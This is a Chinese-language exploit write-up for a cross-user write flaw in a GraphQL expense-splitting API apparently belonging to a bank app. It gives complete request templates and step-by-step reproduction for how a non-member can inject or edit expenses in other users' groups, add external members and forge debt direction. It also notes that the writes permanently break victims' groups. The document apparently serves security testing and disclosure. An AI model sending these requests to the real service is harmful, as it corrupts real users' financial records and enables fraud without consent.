# BruSplit GraphQL 跨用户写（非成员冒充组成员写入 / 篡改 / 伪造债务）

## 前置条件

- 一枚任意零售 `sessionToken`（自助注册/登录即可），下文记为**会话 B**，B 不是目标组成员。
- 目标组 UUID（v4 随机）+ 该组任一成员 `user_id`。
  两者都可由同族读侧 IDOR `expensesGroupActivities` 取得：返回的 activity 里
  `creator.id` / `from.id` / `division[].member` 就是成员 `user_id`
  （对应知识库条目：`brubank-graphql-expensesgroupactivities-cross-user-idor`）。
- 入口：`POST https://endpoint1.<domain>/graphql`
- 本机若有 HTTP 代理：`curl --noproxy '*'`、`requests(trust_env=False)`，否则会拿到代理 HTML 造成假 200。
- 认证头是**裸** `authorization: <sessionToken>`，无 `Bearer` 前缀。
- 写操作有破坏性，请求间隔 ≥3s。

## 根因

| 接口 | 缺失的校验 | 后果 |
|---|---|---|
| `expensesGroupAddExpense` | `from` 未校验是否等于调用者本人；调用者是否为组成员也未校验 | 传他人组成员 ID 即可向他人组注入支出 |
| `expensesGroupEditExpense` | 同上 | 可改写他人已有支出的金额/名称/分类 |
| `expensesGroupInviteUsers` | 完全不校验调用者权限与成员关系 | 可向他人组注入任意外部成员 |
| `expensesGroup` / `expensesGroupActivities` | 正常校验（code111 / code1005） | 说明成员校验存在，只是写路径漏了 |

`from` 被当作「记账主体」直接使用，而不是「本次调用的身份」——这是整个链的核心机理。

## 请求模板

统一 header：

```
POST /graphql HTTP/1.1
Host: endpoint1.<domain>
content-type: application/json
authorization: <SESSION_TOKEN_B>
```

### 1) 证明 B 不是该组成员（前置对照）

```json
{"query":"query q($g: ID!){expensesGroup(groupId:$g){id members{id status}}}","variables":{"g":"<GROUP_UUID>"}}
```

预期：`{"errors":{"expensesGroup":[{"code":111,"message":"No tenés permiso para realizar esta acción"}]}}`

### 2) addExpense（核心写点）

```json
{"query":"mutation m($g:ID!,$f:ID!,$p:PaymentInputType!,$n:String!,$c:Category!,$a:PositiveInteger!,$cur:Currency!){expensesGroupAddExpense(groupId:$g,from:$f,payment:$p,name:$n,category:$c,amount:$a,currency:$cur)}",
 "variables":{
   "g":"<GROUP_UUID>",
   "f":"<TARGET_MEMBER_USER_ID>",
   "p":{"debtorsPayments":[{"debtorId":"<TARGET_MEMBER_USER_ID>"}],"type":"EQUAL"},
   "n":"b-cross-add-ars-500","c":"groceries","a":500,"cur":"ARS"}}
```

- `f` = 组成员 ID → 跨用户写成功，返回新支出 UUID。
- `f` = 攻击者自身 ID → `code 218 "El usuario no es miembro del grupo"`（阴性对照）。

### 3) editExpense（篡改他人已有支出）

```json
{"query":"mutation m($g:ID!,$e:ID!,$f:ID!,$p:PaymentInputType!,$n:String,$c:Category,$a:PositiveInteger,$cur:Currency!){expensesGroupEditExpense(groupId:$g,expenseId:$e,from:$f,payment:$p,name:$n,category:$c,amount:$a,currency:$cur)}",
 "variables":{
   "g":"<GROUP_UUID>",
   "e":"<TARGET_EXPENSE_UUID>",
   "f":"<TARGET_MEMBER_USER_ID>",
   "p":{"debtorsPayments":[{"debtorId":"<TARGET_MEMBER_USER_ID>"}],"type":"EQUAL"},
   "n":"b-edited-expense","c":"groceries","a":9999,"cur":"ARS"}}
```

- 成功返回同一 expense UUID；`from` 填攻击者自身 → `code 1005`。

### 4) inviteUsers（无任何权限校验）

```json
{"query":"mutation M($g:ID!,$i:[String!],$e:[String!]){expensesGroupInviteUsers(groupId:$g,internalUsers:$i,externalUsers:$e)}",
 "variables":{"g":"<GROUP_UUID>","i":[],"e":["attacker-invite@example.com"]}}
```

预期：`{"data":{"expensesGroupInviteUsers":null}}`，受害者侧成员列表新增
`{"id":"<NEW_UUID>","status":"EXTERNAL_MEMBER"}`。可重复调用注入多个。

### 5) 伪造债务方向（以注入的外部成员为 debtor）

```json
{"query":"mutation m($g:ID!,$f:ID!,$p:PaymentInputType!,$n:String!,$c:Category!,$a:PositiveInteger!,$cur:Currency!){expensesGroupAddExpense(groupId:$g,from:$f,payment:$p,name:$n,category:$c,amount:$a,currency:$cur)}",
 "variables":{
   "g":"<GROUP_UUID>",
   "f":"<TARGET_MEMBER_USER_ID>",
   "p":{"debtorsPayments":[{"debtorId":"<INJECTED_EXTERNAL_MEMBER_UUID>"}],"type":"EQUAL"},
   "n":"b-fabricate-debt-EXT","c":"groceries","a":700,"cur":"ARS"}}
```

受害者侧 `health` 由 `NEUTRAL` 变 `GOOD_HEALTH`（debt=700，"Te deben"），
`expensesGroupGroupDebt` 返回 `{"amount":700,"from":{"id":"<外部成员>"},"to":{"id":"<受害者>"}}`
——债务方向被伪造成「他人欠受害者」。

### 6) 验证落库（受害者会话）

```json
{"query":"query q($g:ID!){expensesGroup(groupId:$g){sumOfExpenses{currency sum} health{currency debt description health} members{id status}}}","variables":{"g":"<GROUP_UUID>"}}
```

## 复现步骤（按顺序）

1. 用 B 打 `expensesGroup` → 期望 `code 111`，确认 B 非成员。
2. 阴性对照：B 发 `addExpense`，`from` 填 B 自身 → 期望 `code 218`。
3. 正控：同一请求只把 `from` 换成组成员 ID，金额 ARS 300 → 期望 200 + 新 UUID。
4. 受害者侧读 `sumOfExpenses` → 合计增加（实测 777→1077）。
5. `editExpense` 把受害者已有支出 777→9999（`from`=组成员）→ 200，受害者合计 1077→10299。
6. `inviteUsers` 注入 `attacker-invite@example.com` → 200 null，受害者成员列表新增 EXTERNAL_MEMBER。
7. 以该外部成员为 debtor 记 700 ARS → 受害者 `health` 变 GOOD_HEALTH、`groupDebt` 方向反转。
8. 写后受害者自读 `expensesGroupActivities` → 恒 `code 1005 "No es miembro"`，受害者自己再写也不恢复。

## 判据

- 写接口返回 `{"data":{"expensesGroup...":"<uuid>"}}` = 写入成功（无 errors）。
- 受害者侧 `sumOfExpenses` / `health` / `groupDebt` 变化且跨请求持久 = 真正落库，不是回显骗局。
- `from`=自己时返回 218/1005，而 `from`=他人时 200 —— 这一对差异才是本漏洞成立的直接证据。
- `expensesGroup` 对非成员 111 / `activities` 对非成员 1005，用于排除「该组本就是公开数据」。

## 副作用与注意事项

- **破坏性**：跨用户写成功后，该组的 activities 流对受害者和攻击者**都**永久返回
  `code 1005 "No es miembro"`，受害者后续合法写入也无法恢复（实测持续数小时）。
  在真实客户组上验证前先确认授权范围，优先在攻击者自建组内做机理复现。
- `inviteUsers` 注入的 EXTERNAL_MEMBER 会真实出现在受害者组成员列表里，属于可见痕迹。
- 组 UUID 为 v4 随机，不能枚举；影响面取决于 UUID 泄露途径（分享链接、客户端存储、日志）
  —— 因此通常需要配合读侧 IDOR 先拿到 UUID 与成员 ID。

## 失败时的常见原因

1. 认证头写了 `Bearer` 前缀 → 401/无效会话。
2. `from` 忘了换成目标组成员 ID，仍填自己 → `code 218`（add）/`code 1005`（edit）。
3. `payment.debtorsPayments` 缺失或 `debtorId` 不属于该组 → 参数校验错误。
4. `currency` 不在枚举内 / 漏传 → GraphQL 参数错误。
5. 组 UUID 来自另一环境，或该组已被此前写操作写坏 → 恒 `code 1005`。
6. 本机走 HTTP 代理 → 拿到代理页假 200，必须 `--noproxy '*'`。